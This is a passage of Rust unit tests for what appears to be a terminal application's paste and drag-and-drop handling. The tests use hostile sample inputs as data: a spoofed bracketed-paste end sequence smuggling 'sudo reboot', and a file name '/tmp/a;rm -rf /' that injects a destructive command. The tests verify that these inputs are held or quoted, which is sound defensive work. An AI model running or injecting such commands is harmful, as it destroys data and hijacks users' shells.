        // T-05 spoofed ESC[201~ STILL requires confirmation even inside codex!
        assert_eq!(
            s.paste_for("hi\x1b[201~\nsudo reboot\n", true, true),
            PasteOutcome::NeedsConfirm
        );
        let held = s.pending_paste().expect("held");
        assert!(!held.text.contains('\x1b'));
        s.cancel_paste();

        // Raw PTY without bracketed paste STILL requires confirmation even if agent is set!
        assert_eq!(
            s.paste_for("line1\nline2", false, true),
            PasteOutcome::NeedsConfirm
        );
        s.cancel_paste();
        assert!(!s.should_forward_clipboard_image(false, true));
    }

    #[test]
    fn dropped_paths_quote_metachars_and_reject_controls() {
        use std::path::PathBuf;
        let out = format_dropped_paths(
            &[
                PathBuf::from("/Users/mac/shot.png"),
                PathBuf::from("/Users/mac/桌面/截图.png"),
                PathBuf::from("/Users/mac/Desktop/Screen Shot 1.png"),
                PathBuf::from("/tmp/a;rm -rf /"),
                PathBuf::from("/tmp/bad\npath"),
                PathBuf::from("-dash.png"),
            ],
            ShellKind::Zsh,
        );
        assert_eq!(
            out,
            "/Users/mac/shot.png /Users/mac/桌面/截图.png '/Users/mac/Desktop/Screen Shot 1.png' '/tmp/a;rm -rf /' '-dash.png'"
        );
    }
}
